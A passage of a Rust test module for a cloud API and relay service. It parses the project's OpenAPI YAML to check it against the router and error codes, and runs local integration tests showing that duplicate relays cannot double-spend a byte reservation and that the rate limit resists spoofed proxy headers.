        if t.is_empty() || t == "null" || t == "~" {
            return Ok(YamlVal::Null);
        }
        if t == "{}" {
            return Ok(YamlVal::Map(BTreeMap::new()));
        }
        if t.starts_with('[') && t.ends_with(']') {
            let inner = t[1..t.len() - 1].trim();
            if inner.is_empty() {
                return Ok(YamlVal::Seq(Vec::new()));
            }
            let mut items = Vec::new();
            let mut start = 0usize;
            let mut in_single = false;
            let mut in_double = false;
            let bytes = inner.as_bytes();
            let mut i = 0;
            while i < bytes.len() {
                let b = bytes[i];
                if in_single {
                    if b == b'\'' {
                        in_single = false;
                    }
                } else if in_double {
                    if b == b'\\' {
                        i += 2;
                        continue;
                    }
                    if b == b'"' {
                        in_double = false;
                    }
                } else {
                    if b == b'\'' {
                        in_single = true;
                    } else if b == b'"' {
                        in_double = true;
                    } else if b == b',' {
                        items.push(parse_inline_yaml_val(&inner[start..i])?);
                        start = i + 1;
                    }
                }
                i += 1;
            }
            items.push(parse_inline_yaml_val(&inner[start..])?);
            return Ok(YamlVal::Seq(items));
        }
        if (t.starts_with('"') && t.ends_with('"')) || (t.starts_with('\'') && t.ends_with('\'')) {
            return Ok(YamlVal::Str(unquote_yaml_scalar(t)));
        }
        if t == "true" {
            return Ok(YamlVal::Bool(true));
        }
        if t == "false" {
            return Ok(YamlVal::Bool(false));
        }
        if let Ok(n) = t.parse::<i64>() {
            return Ok(YamlVal::Int(n));
        }
        Ok(YamlVal::Str(t.to_string()))
    }

    fn parse_yaml_block_scalar(
        lines: &[YamlLine<'_>],
        idx: &mut usize,
        parent_indent: usize,
        folded: bool,
    ) -> YamlVal {
        let mut parts = Vec::new();
        while *idx < lines.len() && lines[*idx].indent > parent_indent {
            parts.push(lines[*idx].content);
            *idx += 1;
        }
        let joined = if folded {
            parts.join(" ")
        } else {
            parts.join("\n")
        };
        YamlVal::Str(joined)
    }

    fn parse_yaml_value_after_key(
        val_part: &str,
        lines: &[YamlLine<'_>],
        idx: &mut usize,
        parent_indent: usize,
    ) -> Result<YamlVal, String> {
        if val_part == ">" || val_part == ">-" {
            return Ok(parse_yaml_block_scalar(lines, idx, parent_indent, true));
        }
        if val_part == "|" || val_part == "|-" {
            return Ok(parse_yaml_block_scalar(lines, idx, parent_indent, false));
        }
        if !val_part.is_empty() {
            return parse_inline_yaml_val(val_part);
        }
        if *idx < lines.len() {
            let next = &lines[*idx];
            if next.indent > parent_indent {
                return parse_yaml_block(lines, idx, next.indent);
            }
            if next.indent == parent_indent
                && (next.content.starts_with("- ") || next.content == "-")
            {
                return parse_yaml_block(lines, idx, parent_indent);
            }
        }
        Ok(YamlVal::Null)
    }

    fn is_seq_line(content: &str) -> bool {
        content == "-" || content.starts_with("- ")
    }

    fn parse_yaml_block(
        lines: &[YamlLine<'_>],
        idx: &mut usize,
        expected_indent: usize,
    ) -> Result<YamlVal, String> {
        if *idx >= lines.len() {
            return Ok(YamlVal::Null);
        }
        if is_seq_line(lines[*idx].content) {
            let mut seq = Vec::new();
            while *idx < lines.len()
                && lines[*idx].indent == expected_indent
                && is_seq_line(lines[*idx].content)
            {
                let item_line = &lines[*idx];
                let after_dash = item_line.content[1..].trim_start();
                let spaces_after_dash = item_line.content[1..].len() - after_dash.len();
                let item_col = expected_indent + 1 + spaces_after_dash;
                *idx += 1;

                if after_dash.is_empty() {
                    if *idx < lines.len() && lines[*idx].indent > expected_indent {
                        let child_indent = lines[*idx].indent;
                        seq.push(parse_yaml_block(lines, idx, child_indent)?);
                    } else {
                        seq.push(YamlVal::Null);
                    }
                } else if let Some((first_key, first_val_part)) = split_yaml_key_val(after_dash) {
                    let mut map = BTreeMap::new();
                    let first_val =
                        parse_yaml_value_after_key(first_val_part, lines, idx, item_col)?;
                    map.insert(first_key, first_val);

                    while *idx < lines.len()
                        && lines[*idx].indent == item_col
                        && !is_seq_line(lines[*idx].content)
                    {
                        let l = &lines[*idx];
                        let (k, vp) = split_yaml_key_val(l.content).ok_or_else(|| {
                            format!("YAML line {}: expected key: val in sequence map", l.line_no)
                        })?;
                        if map.contains_key(&k) {
                            return Err(format!(
                                "YAML line {}: duplicate key `{k}` in sequence map",
                                l.line_no
                            ));
                        }
                        *idx += 1;
                        let v = parse_yaml_value_after_key(vp, lines, idx, item_col)?;
                        map.insert(k, v);
                    }
                    seq.push(YamlVal::Map(map));
                } else {
                    seq.push(parse_inline_yaml_val(after_dash)?);
                }
            }
            Ok(YamlVal::Seq(seq))
        } else {
            let mut map = BTreeMap::new();
            while *idx < lines.len()
                && lines[*idx].indent == expected_indent
                && !is_seq_line(lines[*idx].content)
            {
                let l = &lines[*idx];
                let (k, vp) = split_yaml_key_val(l.content).ok_or_else(|| {
                    format!(
                        "YAML line {} (indent {}): expected key: val, got `{}`",
                        l.line_no, l.indent, l.content
                    )
                })?;
                if map.contains_key(&k) {
                    return Err(format!("YAML line {}: duplicate key `{k}`", l.line_no));
                }
                *idx += 1;
                let v = parse_yaml_value_after_key(vp, lines, idx, expected_indent)?;
                map.insert(k, v);
            }
            Ok(YamlVal::Map(map))
        }
    }

    fn parse_yaml_document(src: &str) -> Result<YamlVal, String> {
        let lines = tokenize_yaml_lines(src)?;
        if lines.is_empty() {
            return Ok(YamlVal::Null);
        }
        let mut idx = 0;
        let root_indent = lines[0].indent;
        let val = parse_yaml_block(&lines, &mut idx, root_indent)?;
        if idx != lines.len() {
            return Err(format!(
                "YAML parser stopped early at line {} (indent {}): `{}`",
                lines[idx].line_no, lines[idx].indent, lines[idx].content
            ));
        }
        Ok(val)
    }

    fn extract_rust_fn_body<'a>(src: &'a str, signature_prefix: &str) -> &'a str {
        let start = src
            .find(signature_prefix)
            .unwrap_or_else(|| panic!("missing signature `{signature_prefix}`"));
        let rest = &src[start..];
        let bytes = rest.as_bytes();
        let mut i = 0usize;
        let mut depth = 0usize;
        let mut body_start = None;
        let mut in_str = false;
        let mut in_line_comment = false;
        let mut in_block_comment = false;

        while i < bytes.len() {
            if in_line_comment {
                if bytes[i] == b'\n' {
                    in_line_comment = false;
                }
                i += 1;
                continue;
            }
            if in_block_comment {
                if i + 1 < bytes.len() && bytes[i] == b'*' && bytes[i + 1] == b'/' {
                    in_block_comment = false;
                    i += 2;
                    continue;
                }
                i += 1;
                continue;
            }
            if in_str {
                if bytes[i] == b'\\' {
                    i += 2;
                    continue;
                }
                if bytes[i] == b'"' {
                    in_str = false;
                }
                i += 1;
                continue;
            }
            if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'/' {
                in_line_comment = true;
                i += 2;
                continue;
            }
            if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'*' {
                in_block_comment = true;
                i += 2;
                continue;
            }
            if bytes[i] == b'"' {
                in_str = true;
                i += 1;
                continue;
            }
            if bytes[i] == b'{' {
                if body_start.is_none() {
                    body_start = Some(i);
                }
                depth += 1;
            } else if bytes[i] == b'}' {
                depth = depth.saturating_sub(1);
                if depth == 0 && let Some(bs) = body_start {
                    return &rest[bs..=i];
                }
            }
            i += 1;
        }
        panic!("unterminated brace block for `{signature_prefix}`");
    }

    fn extract_axum_router_operations(lib_src: &str) -> std::collections::BTreeSet<(String, String)> {
        let body = extract_rust_fn_body(lib_src, "pub fn build_router(");
        let bytes = body.as_bytes();
        let mut ops = std::collections::BTreeSet::new();
        let mut cursor = 0usize;

        while let Some(rel) = body[cursor..].find(".route(") {
            let call_start = cursor + rel + ".route(".len();
            let mut i = call_start;
            let mut depth = 1usize;
            let mut in_str = false;
            let mut in_line_comment = false;
            while i < bytes.len() && depth > 0 {
                if in_line_comment {
                    if bytes[i] == b'\n' {
                        in_line_comment = false;
                    }
                    i += 1;
                    continue;
                }
                if in_str {
                    if bytes[i] == b'\\' {
                        i += 2;
                        continue;
                    }
                    if bytes[i] == b'"' {
                        in_str = false;
                    }
                    i += 1;
                    continue;
                }
                if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'/' {
                    in_line_comment = true;
                    i += 2;
                    continue;
                }
                match bytes[i] {
                    b'"' => in_str = true,
                    b'(' => depth += 1,
                    b')' => depth -= 1,
                    _ => {}
                }
                i += 1;
            }
            assert_eq!(depth, 0, "unclosed .route(...) call");
            let args = &body[call_start..i - 1];
            let first_quote = args.find('"').expect("route path opening quote");
            let rest_after_open = &args[first_quote + 1..];
            let end_quote = rest_after_open.find('"').expect("route path closing quote");
            let path = rest_after_open[..end_quote].to_string();
            let handler_expr = &rest_after_open[end_quote + 1..];

            let mut matched_any = false;
            for (kw, http_method) in [
                ("get", "GET"),
                ("post", "POST"),
                ("put", "PUT"),
                ("delete", "DELETE"),
                ("patch", "PATCH"),
            ] {
                let mut pos = 0usize;
                while let Some(hit) = handler_expr[pos..].find(kw) {
                    let abs = pos + hit;
                    let prev_ok = abs == 0 || {
                        let prev = handler_expr.as_bytes()[abs - 1];
                        !prev.is_ascii_alphanumeric() && prev != b'_' && prev != b':'
                    };
                    let after_kw = handler_expr[abs + kw.len()..].trim_start();
                    if prev_ok && after_kw.starts_with('(') {
                        ops.insert((http_method.to_string(), path.clone()));
                        matched_any = true;
                    }
                    pos = abs + kw.len();
                }
            }
            assert!(
                matched_any,
                "failed to extract any HTTP method from .route({path:?}, ...)"
            );
            cursor = i;
        }

        ops
    }

    fn extract_emitted_error_codes(
        lib_src: &str,
        sec_src: &str,
    ) -> std::collections::BTreeSet<String> {
        let mut codes = std::collections::BTreeSet::new();

        let into_resp_impl = extract_rust_fn_body(lib_src, "impl IntoResponse for CloudError");
        let mut pos = 0usize;
        while let Some(hit) = into_resp_impl[pos..].find("StatusCode::") {
            let after_status = &into_resp_impl[pos + hit..];
            if let Some(q1) = after_status.find('"') {
                let tail = &after_status[q1 + 1..];
                if let Some(q2) = tail.find('"') {
                    let code = &tail[..q2];
                    if !code.is_empty()
                        && code
                            .bytes()
                            .all(|b| b.is_ascii_uppercase() || b == b'_' || b.is_ascii_digit())
                    {
                        codes.insert(code.to_string());
                    }
                }
            }
            pos += hit + "StatusCode::".len();
        }

        let rate_mw = extract_rust_fn_body(sec_src, "pub async fn rate_limit_middleware(");
        let mut mw_pos = 0usize;
        while let Some(code_idx) = rate_mw[mw_pos..].find("\"code\"") {
            let after_key = &rate_mw[mw_pos + code_idx + "\"code\"".len()..];
            if let Some(q1) = after_key.find('"') {
                let tail = &after_key[q1 + 1..];
                if let Some(q2) = tail.find('"') {
                    let code = &tail[..q2];
                    if !code.is_empty() {
                        codes.insert(code.to_string());
                    }
                }
            }
            mw_pos += code_idx + "\"code\"".len();
        }

        codes
    }

    fn collect_yaml_refs<'a>(val: &'a YamlVal, out: &mut Vec<&'a str>) {
        match val {
            YamlVal::Seq(items) => {
                for item in items {
                    collect_yaml_refs(item, out);
                }
            }
            YamlVal::Map(map) => {
                for (k, v) in map {
                    if k == "$ref"
                        && let Some(target) = v.as_str()
                    {
                        out.push(target);
                    }
                    collect_yaml_refs(v, out);
                }
            }
            _ => {}
        }
    }

    fn resolve_yaml_pointer<'a>(root: &'a YamlVal, pointer: &str) -> Option<&'a YamlVal> {
        let path = pointer.strip_prefix("#/")?;
        let mut cur = root;
        for seg in path.split('/') {
            let unescaped = seg.replace("~1", "/").replace("~0", "~");
            cur = cur.get(&unescaped)?;
        }
        Some(cur)
    }

    fn extract_path_placeholders(path: &str) -> Vec<String> {
        let mut out = Vec::new();
        let mut rest = path;
        while let Some(open) = rest.find('{') {
            let after = &rest[open + 1..];
            let close = after.find('}').expect("closing brace in route path");
            out.push(after[..close].to_string());
            rest = &after[close + 1..];
        }
        out
    }

    #[test]
    fn openapi_matches_router_routes_and_error_codes() {
        let lib_src = include_str!("lib.rs");
        let sec_src = include_str!("security.rs");
        let yaml_src = include_str!("../openapi.yaml");

        // Ensure YAML parser rejects malformed inputs rather than silently succeeding.
        assert!(parse_yaml_document("a: 1\na: 2\n").is_err());
        assert!(parse_yaml_document("\ta: 1\n").is_err());

        let doc = parse_yaml_document(yaml_src).expect("parse apps/cloud-api/openapi.yaml");
        assert_eq!(doc.get("openapi").and_then(YamlVal::as_str), Some("3.0.3"));
        assert!(
            doc.get("info")
                .and_then(|v| v.get("title"))
                .and_then(YamlVal::as_str)
                .is_some_and(|s| !s.is_empty()),
            "openapi.yaml must declare non-empty info.title"
        );

        let router_ops = extract_axum_router_operations(lib_src);
        let router_paths: std::collections::BTreeSet<String> =
            router_ops.iter().map(|(_, p)| p.clone()).collect();
        assert_eq!(router_paths.len(), 94, "expected 94 Axum route paths");
        assert_eq!(router_ops.len(), 104, "expected 104 Axum HTTP operations");

        let paths_map = doc
            .get("paths")
            .and_then(YamlVal::as_map)
            .expect("openapi.yaml paths mapping");
        let mut spec_ops = std::collections::BTreeSet::new();
        let mut operation_ids = std::collections::BTreeSet::new();

        let security_schemes = doc
            .get("components")
            .and_then(|c| c.get("securitySchemes"))
            .and_then(YamlVal::as_map)
            .expect("components.securitySchemes mapping");
        for required_scheme in [
            "BearerAuth",
            "AdminSecretAuth",
            "AdminTotpAuth",
            "BillingSignatureAuth",
            "RelaySignatureAuth",
            "GrantSignatureAuth",
        ] {
            assert!(
                security_schemes.contains_key(required_scheme),
                "missing securityScheme `{required_scheme}`"
            );
        }

        for (path, path_item) in paths_map {
            let path_obj = path_item.as_map().expect("path item mapping");
            let expected_path_params = extract_path_placeholders(path);

            for (method_key, op_val) in path_obj {
                let method_upper = method_key.to_ascii_uppercase();
                if !matches!(
                    method_upper.as_str(),
                    "GET" | "POST" | "PUT" | "DELETE" | "PATCH"
                ) {
                    continue;
                }
                assert!(
                    spec_ops.insert((method_upper.clone(), path.clone())),
                    "duplicate OpenAPI operation {method_upper} {path}"
                );

                let op = op_val.as_map().expect("operation mapping");
                let op_id = op
                    .get("operationId")
                    .and_then(YamlVal::as_str)
                    .unwrap_or_else(|| panic!("missing operationId for {method_upper} {path}"));
                assert!(
                    operation_ids.insert(op_id.to_string()),
                    "duplicate operationId `{op_id}`"
                );

                // Verify every `{param}` placeholder is declared as a required path parameter.
                let mut declared_path_params = std::collections::BTreeSet::new();
                if let Some(params_seq) = op.get("parameters").and_then(YamlVal::as_seq) {
                    for p in params_seq {
                        let p_map = p.as_map().expect("parameter object");
                        assert!(
                            p_map.contains_key("schema"),
                            "parameter missing schema on {method_upper} {path}"
                        );
                        if p_map.get("in").and_then(YamlVal::as_str) == Some("path") {
                            assert_eq!(
                                p_map.get("required"),
                                Some(&YamlVal::Bool(true)),
                                "path parameter must be required=true on {method_upper} {path}"
                            );
                            if let Some(name) = p_map.get("name").and_then(YamlVal::as_str) {
                                declared_path_params.insert(name.to_string());
                            }
                        }
                    }
                }
                for expected_param in &expected_path_params {
                    assert!(
                        declared_path_params.contains(expected_param),
                        "missing path parameter `{expected_param}` on {method_upper} {path}"
                    );
                }

                // Verify operation security requirements reference declared securitySchemes.
                if let Some(sec_seq) = op.get("security").and_then(YamlVal::as_seq) {
                    for sec_req in sec_seq {
                        let sec_map = sec_req.as_map().expect("security requirement object");
                        for scheme_name in sec_map.keys() {
                            assert!(
                                security_schemes.contains_key(scheme_name),
                                "unknown security scheme `{scheme_name}` on {method_upper} {path}"
                            );
                        }
                    }
                }

                // Verify requestBody (when present) has content + schema.
                if let Some(rb) = op.get("requestBody") {
                    let rb_content = rb
                        .get("content")
                        .and_then(YamlVal::as_map)
                        .unwrap_or_else(|| {
                            panic!("requestBody missing content on {method_upper} {path}")
                        });
                    assert!(
                        !rb_content.is_empty(),
                        "empty requestBody content on {method_upper} {path}"
                    );
                    for (ct, media) in rb_content {
                        assert!(
                            media.get("schema").is_some(),
                            "requestBody `{ct}` missing schema on {method_upper} {path}"
                        );
                    }
                }

                // Verify responses has at least one 2xx entry with content schema.
                let responses = op
                    .get("responses")
                    .and_then(YamlVal::as_map)
                    .unwrap_or_else(|| panic!("missing responses on {method_upper} {path}"));
                let mut has_2xx = false;
                for (status, resp_val) in responses {
                    if status.starts_with('2') {
                        has_2xx = true;
                        let content = resp_val
                            .get("content")
                            .and_then(YamlVal::as_map)
                            .unwrap_or_else(|| {
                                panic!("2xx response `{status}` missing content on {method_upper} {path}")
                            });
                        assert!(
                            !content.is_empty(),
                            "empty 2xx response content on {method_upper} {path}"
                        );
                        for (ct, media) in content {
                            assert!(
                                media.get("schema").is_some(),
                                "response `{status}` `{ct}` missing schema on {method_upper} {path}"
                            );
                        }
                    }
                }
                let is_deprecated = op.get("deprecated") == Some(&YamlVal::Bool(true));
                assert!(
                    has_2xx || (is_deprecated && responses.contains_key("410")),
                    "operation {method_upper} {path} must define at least one 2xx response (or 410 if deprecated)"
                );
            }
        }

        let missing_in_spec: Vec<_> = router_ops.difference(&spec_ops).collect();
        let extra_in_spec: Vec<_> = spec_ops.difference(&router_ops).collect();
        assert!(
            missing_in_spec.is_empty() && extra_in_spec.is_empty(),
            "OpenAPI route+method mismatch! missing_in_spec={missing_in_spec:?}, extra_in_spec={extra_in_spec:?}"
        );

        // Verify 1:1 parity of emitted error codes against components.schemas.ErrorCode.enum.
        let actual_error_codes = extract_emitted_error_codes(lib_src, sec_src);
        assert_eq!(actual_error_codes.len(), 13, "expected 13 emitted error codes");

        let schemas = doc
            .get("components")
            .and_then(|c| c.get("schemas"))
            .and_then(YamlVal::as_map)
            .expect("components.schemas mapping");

        let spec_error_codes: std::collections::BTreeSet<String> = schemas
            .get("ErrorCode")
            .and_then(|s| s.get("enum"))
            .and_then(YamlVal::as_seq)
            .expect("components.schemas.ErrorCode.enum")
            .iter()
            .map(|v| {
                v.as_str()
                    .expect("ErrorCode enum element must be string")
                    .to_string()
            })
            .collect();

        let missing_err: Vec<_> = actual_error_codes.difference(&spec_error_codes).collect();
        let extra_err: Vec<_> = spec_error_codes.difference(&actual_error_codes).collect();
        assert!(
            missing_err.is_empty() && extra_err.is_empty(),
            "OpenAPI ErrorCode mismatch! missing_err={missing_err:?}, extra_err={extra_err:?}"
        );

        // Verify ErrorResponse schema structure.
        let err_resp = schemas
            .get("ErrorResponse")
            .expect("components.schemas.ErrorResponse");
        assert_eq!(
            err_resp.get("type").and_then(YamlVal::as_str),
            Some("object")
        );
        let err_required: std::collections::BTreeSet<&str> = err_resp
            .get("required")
            .and_then(YamlVal::as_seq)
            .expect("ErrorResponse.required")
            .iter()
            .filter_map(YamlVal::as_str)
            .collect();
        for field in ["ok", "code", "error"] {
            assert!(
                err_required.contains(field),
                "ErrorResponse.required missing `{field}`"
            );
        }
        assert_eq!(
            err_resp
                .get("properties")
                .and_then(|p| p.get("code"))
                .and_then(|c| c.get("$ref"))
                .and_then(YamlVal::as_str),
            Some("#/components/schemas/ErrorCode")
        );

        // Verify every `$ref` in openapi.yaml resolves to an existing component.
        let mut refs = Vec::new();
        collect_yaml_refs(&doc, &mut refs);
        assert!(!refs.is_empty(), "expected $ref links in openapi.yaml");
        for r in refs {
            assert!(
                resolve_yaml_pointer(&doc, r).is_some(),
                "dangling OpenAPI $ref `{r}`"
            );
        }
    }

    #[tokio::test]
    async fn r11_two_live_relays_with_same_relay_id_cannot_double_spend_2048b_reservation() {
        use tokio::sync::Barrier;

        let (_dir, _state, cloud_url, cloud_handle) = spawn_cloud("r11-same-id").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let meta_pub: serde_json::Value = client
            .get(format!("{cloud_url}/v1/meta/relay-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let relay_pub = meta_pub["public_key_b64"].as_str().unwrap().to_string();

        // Spin up TWO live axum Relay servers intentionally misconfigured with the EXACT SAME relay_id!
        let dir_r1 = TempDir::new("r11-dup-1");
        let dir_r2 = TempDir::new("r11-dup-2");
        let r1_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_r1.0),
        )
        .unwrap()
        .with_relay_id("relay-shared-dup");
        let r2_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_r2.0),
        )
        .unwrap()
        .with_relay_id("relay-shared-dup");
        assert_eq!(r1_state.relay_id, "relay-shared-dup");
        assert_eq!(r2_state.relay_id, "relay-shared-dup");
        assert_ne!(
            r1_state.instance_id, r2_state.instance_id,
            "each live Relay must have a unique per-boot instance_id"
        );
        let r1_ref = r1_state.clone();
        let r2_ref = r2_state.clone();

        let l1 = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_r1 = format!("http://{}", l1.local_addr().unwrap());
        let h1 = tokio::spawn(async move {
            let _ = axum::serve(l1, build_relay_router(r1_state)).await;
        });
        let l2 = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_r2 = format!("http://{}", l2.local_addr().unwrap());
        let h2 = tokio::spawn(async move {
            let _ = axum::serve(l2, build_relay_router(r2_state)).await;
        });

        // 1. Sequential double-spend attempt on a 2048B reservation (1500B on Relay 1, then 1500B on Relay 2)
        let (uid, tok) = register_and_pay(&client, &cloud_url, "r11-seq@p2p.test", true).await;
        let sp: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "name": "R11 Same Relay ID Seq" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        let burn = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_r11_burn_seq",
                "user_id": uid,
                "shared_project_id": sp_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn))
                .header("Content-Type", "application/json")
                .body(burn)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let tkt_1: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "node_id": "nd_r11_1",
                    "relay_id": "relay-shared-dup"
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        let tkt_2: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "node_id": "nd_r11_2",
                    "relay_id": "relay-shared-dup"
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(tkt_1.reserved_bytes, 2048);
        assert_eq!(tkt_1.reservation_id, tkt_2.reservation_id);

        // Relay 1 claims reservation and relays 1500B -> 200 OK
        let up_r1 = client
            .put(format!("{url_r1}/v1/relay/chunks/r11_seq_1/0"))
            .header("X-Relay-Ticket", tkt_1.to_header_b64().unwrap())
            .body(vec![0x11u8; 1500])
            .send()
            .await
            .unwrap();
        assert_eq!(up_r1.status(), StatusCode::OK);

        // Relay 2 (same relay_id!) attempts 1500B on same reservation via tkt_1 AND tkt_2 -> REJECTED 409 BEFORE relaying!
        for (idx, tkt) in [&tkt_1, &tkt_2].into_iter().enumerate() {
            let up_r2 = client
                .put(format!("{url_r2}/v1/relay/chunks/r11_seq_dup_{idx}/0"))
                .header("X-Relay-Ticket", tkt.to_header_b64().unwrap())
                .body(vec![0x22u8; 1500])
                .send()
                .await
                .unwrap();
            assert_eq!(
                up_r2.status(),
                StatusCode::CONFLICT,
                "second Relay with same relay_id must be rejected with 409 Conflict before relaying bytes"
            );
        }
        assert_eq!(r2_ref.meter.total_for_user(&uid), 0);
        assert_eq!(r2_ref.meter.pending_bytes(), 0);
        assert_eq!(r2_ref.store.stats_counts().unwrap().1, 0);

        // Relay 1 can still consume its remaining 548B (1500 + 548 = 2048B), and +1B fails with 402!
        let up_r1_rem = client
            .put(format!("{url_r1}/v1/relay/chunks/r11_seq_rem/0"))
            .header("X-Relay-Ticket", tkt_1.to_header_b64().unwrap())
            .body(vec![0x33u8; 548])
            .send()
            .await
            .unwrap();
        assert_eq!(up_r1_rem.status(), StatusCode::OK);
        let up_r1_over = client
            .put(format!("{url_r1}/v1/relay/chunks/r11_seq_over/0"))
            .header("X-Relay-Ticket", tkt_1.to_header_b64().unwrap())
            .body(vec![0x44u8; 1])
            .send()
            .await
            .unwrap();
        assert_eq!(up_r1_over.status(), StatusCode::PAYMENT_REQUIRED);

        assert!(
            client
                .post(format!("{url_r1}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        assert!(
            client
                .post(format!("{url_r2}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        let me_seq: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_seq["relay_total_used_bytes"], db::ONE_TB_BYTES);
        assert_eq!(me_seq["relay_remaining_bytes"], 0);
        assert_eq!(r1_ref.meter.total_for_user(&uid), 2048);

        // 2. Concurrent Barrier race across Relay 1 & Relay 2 with the exact same 2048B reservation!
        let (uid_race, tok_race) =
            register_and_pay(&client, &cloud_url, "r11-race@p2p.test", true).await;
        let sp_race: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok_race)
            .json(&serde_json::json!({ "name": "R11 Concurrent Race" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_race_id = sp_race["shared_project_id"].as_str().unwrap().to_string();
        let burn_race = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_r11_burn_race",
                "user_id": uid_race,
                "shared_project_id": sp_race_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn_race))
                .header("Content-Type", "application/json")
                .body(burn_race)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let tkt_race: RelayTicket = serde_json::from_value(
            client
                .post(format!(
                    "{cloud_url}/v1/shared-projects/{sp_race_id}/relay-ticket"
                ))
                .bearer_auth(&tok_race)
                .json(&serde_json::json!({
                    "node_id": "nd_r11_race",
                    "relay_id": "relay-shared-dup",
                    "requested_bytes": 2048
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        let hdr_race = tkt_race.to_header_b64().unwrap();

        let barrier = Arc::new(Barrier::new(2));
        let mut race_handles = Vec::new();
        for (idx, relay_url) in [url_r1.clone(), url_r2.clone()].into_iter().enumerate() {
            let b = barrier.clone();
            let c = client.clone();
            let h = hdr_race.clone();
            race_handles.push(tokio::spawn(async move {
                b.wait().await;
                c.put(format!("{relay_url}/v1/relay/chunks/r11_race_{idx}/0"))
                    .header("X-Relay-Ticket", h)
                    .body(vec![0x55u8; 1500])
                    .send()
                    .await
                    .unwrap()
                    .status()
            }));
        }
        let s1 = race_handles.remove(0).await.unwrap();
        let s2 = race_handles.remove(0).await.unwrap();
        assert!(
            (s1 == StatusCode::OK && s2 == StatusCode::CONFLICT)
                || (s1 == StatusCode::CONFLICT && s2 == StatusCode::OK),
            "exactly one Relay must claim reservation (200) and the other must be rejected (409), got ({s1}, {s2})"
        );

        assert!(
            client
                .post(format!("{url_r1}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        assert!(
            client
                .post(format!("{url_r2}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        let me_race: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok_race)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            me_race["relay_total_used_bytes"],
            (db::ONE_TB_BYTES - 2048) + 1500
        );
        assert_eq!(me_race["relay_remaining_bytes"], 548);

        // 3. Non-prod Relays without explicit WPMMCC_RELAY_ID get distinct persisted relay-<uuid> IDs
        //    and cannot double-spend a default reservation either.
        let dir_auto_a = TempDir::new("r11-auto-a");
        let dir_auto_b = TempDir::new("r11-auto-b");
        let auto_a = RelayState::new_with_config(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_auto_a.0),
            None,
        )
        .unwrap();
        let auto_b = RelayState::new_with_config(
            relay_pub,
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_auto_b.0),
            None,
        )
        .unwrap();
        assert_ne!(auto_a.relay_id, "relay-default");
        assert_ne!(auto_b.relay_id, "relay-default");
        assert_ne!(auto_a.relay_id, auto_b.relay_id);

        h1.abort();
        h2.abort();
        cloud_handle.abort();
    }

    #[tokio::test]
    async fn r13_untrusted_cf_connecting_ip_cannot_bypass_rate_limit_and_db_failure_fails_closed_503()
    {
        // Part A: Default `trust_proxy_headers = false` ignores spoofed CF-Connecting-IP / X-Forwarded-For / X-Real-IP
        let dir_a = TempDir::new("r13-untrusted");
        let db_a = CloudDb::open(&dir_a.0.join("cloud.sqlite")).unwrap();
        let state_a = CloudState::new(
            db_a,
            dir_a.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(3)
        .with_trust_proxy_headers(false);
        let state_a_ref = state_a.clone();
